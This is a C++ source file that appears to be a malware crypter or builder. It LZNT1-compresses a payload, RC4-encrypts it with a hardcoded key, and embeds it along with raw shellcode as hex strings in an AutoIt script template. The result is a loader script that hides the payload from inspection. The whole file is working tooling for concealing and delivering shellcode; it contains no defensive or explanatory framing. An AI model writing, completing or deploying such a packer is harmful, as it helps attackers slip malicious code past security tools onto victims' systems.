#include <filesystem>
#include <format>
#include <fstream>
#include <iostream>
#include <print>
#include <span>
#include <string_view>
#include <vector>

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include <Windows.h>
#include "rc4.hpp"

typedef long NTSTATUS;
using RtlCompressBuffer_t = NTSTATUS(NTAPI*)(USHORT CompressionFormatAndEngine, PUCHAR UncompressedBuffer, ULONG  UncompressedBufferSize, PUCHAR CompressedBuffer, ULONG CompressedBufferSize, ULONG UncompressedChunkSize, PULONG FinalCompressedSize, PVOID WorkSpace);
using RtlGetCompressionWorkSpaceSize_t = NTSTATUS(NTAPI*)(USHORT CompressionFormatAndEngine, PULONG CompressBufferWorkSpaceSize, PULONG CompressFragmentWorkSpaceSize);

std::wstring read_file_as_string(const std::filesystem::path& path) {
    std::wifstream file{ path };

    // ~basic_ifstream() closes the file handle
    return std::wstring{
        std::istreambuf_iterator<wchar_t>{file},
        std::istreambuf_iterator<wchar_t>()
    };
}

std::vector<std::byte> read_file_bytes(const std::filesystem::path& path) {
    std::basic_ifstream<std::byte> file{ path, std::ios::binary };

    // ~basic_ifstream() closes the file handle
    return std::vector<std::byte>{
        std::istreambuf_iterator<std::byte>{file},
        std::istreambuf_iterator<std::byte>()
    };
}

std::wstring format_bytes(std::span<std::byte> bytes) {
    constexpr const wchar_t* format = L"{:02x}";
    size_t bytes_size = bytes.size_bytes();
    std::wstring formatted;

    // Reserving space up front to prevent reallocations
    // There is a '"& _\n"' for every 1024 bytes
    size_t lines = bytes_size / 1024;
    // Format each byte as "FF" and account for newlines and surrounding quotes
    formatted.reserve(2 + (bytes_size * (5 * sizeof(wchar_t))) + (lines * 6));

    formatted += L'"';
    for (size_t i = 0; i < bytes.size(); i++) {
        // Wrap the array 
        if ((i % 1024) == 0 && i > 0) {
            formatted += L"\"& _\n\"";
        }
        formatted += std::format(format, std::to_integer<uint8_t>(bytes[i]));
    }
    formatted += L'"';
    return formatted;
}

void write_file(std::wstring content, const std::filesystem::path& path) {
    std::wofstream outfile{ path };

    try {
        outfile << content;
    }
    catch (const std::exception& e) {
        std::println("ERROR] Failed to write to output file: {}", e.what());
        exit(EXIT_FAILURE);
    }
}

// Compresses and encrypts payload, and fills in provided template files
int main(int argc, char* argv[]) {
    if (argc < 5) {
        std::println("{} usage: [OUTPUT_FILE] [TEMPLATE_FILE] [PAYLOAD_FILE] [SHELLCODE_FILE]", argv[0]);
    }
    std::println("[DEBUG] Packaging autoit script template.");

    auto output_path = std::filesystem::absolute(argv[1]);
    std::wstring script_template = read_file_as_string(std::filesystem::absolute(argv[2]));
    auto payload_bytes = read_file_bytes(std::filesystem::absolute(argv[3]));
    auto shellcode_bytes = read_file_bytes(std::filesystem::absolute(argv[4]));
    size_t original_payload_size = payload_bytes.size();

    // Compress payload
    std::println("[DEBUG] Compressing payload.");
    std::vector<std::byte> compressed_buf(original_payload_size);
    DWORD compressed_size = 0;
    RtlCompressBuffer_t fp_RtlCompressBuffer = reinterpret_cast<RtlCompressBuffer_t>(GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCompressBuffer"));
    RtlGetCompressionWorkSpaceSize_t fp_RtlGetCompressionWorkSpaceSize = reinterpret_cast<RtlGetCompressionWorkSpaceSize_t>(GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlGetCompressionWorkSpaceSize"));
    ULONG buf_workspace_size;
    ULONG frag_workspace_size; // unused
    NTSTATUS n_result = fp_RtlGetCompressionWorkSpaceSize(
        COMPRESSION_FORMAT_LZNT1,
        &buf_workspace_size,
        &frag_workspace_size
    );
    if (n_result) {
        std::println("[ERROR] Failed to get compression workspace size. RtlGetCompressionWorkSpaceSize returned NTSTATUS: ", (DWORD)n_result);
        exit(EXIT_FAILURE);
    }
    std::vector<unsigned char> workspace_buf(buf_workspace_size);
    n_result = fp_RtlCompressBuffer(
        COMPRESSION_FORMAT_LZNT1,
        reinterpret_cast<PUCHAR>(payload_bytes.data()),
        original_payload_size,
        reinterpret_cast<PUCHAR>(compressed_buf.data()),
        compressed_buf.size(),
        4096,
        &compressed_size,
        reinterpret_cast<PVOID>(workspace_buf.data())
    );
    if (n_result) {
        std::println("[ERROR] Failed to compress payload. RtlCompressBuffer returned NTSTATUS: ", (DWORD)n_result);
        exit(EXIT_FAILURE);
    }
    std::cout << "[DEBUG] Compressed payload from " << original_payload_size << " to " << compressed_size << " bytes" << std::endl;
    compressed_buf.resize(compressed_size);

    // RC4-encrypt compressed payload
    std::println("[DEBUG] RC4-encrypting compressed payload.");
    unsigned char key[] = {0x1a,0x79,0xc1,0x43,0xd0,0xee,0x36,0x96,0xce,0xc4,0xb1,0x8a,0xf8,0xaf,0x8a,0x4f,0xd7,0x98,0xbd,0x29,0xfb,0xa7,0x0a,0x39,0x0d,0x5f,0xc6,0xbb,0xf2,0x3b,0x0b,0x9d};
    RC4CryptInPlace(
        reinterpret_cast<unsigned char*>(compressed_buf.data()),
        compressed_size,
        key,
        sizeof(key)
    );

    // Get template elements
    std::wstring compressed_payload_str = format_bytes(compressed_buf);
    std::wstring shellcode_str = format_bytes(shellcode_bytes);
    size_t shellcode_size = shellcode_bytes.size();

    // Fill in template
    auto filled = std::vformat(
        script_template,
        std::make_wformat_args(compressed_payload_str, compressed_size, original_payload_size, shellcode_str, shellcode_size)
    );

    std::println("[DEBUG] Writing final script.");
    write_file(filled, output_path);

    return EXIT_SUCCESS;
}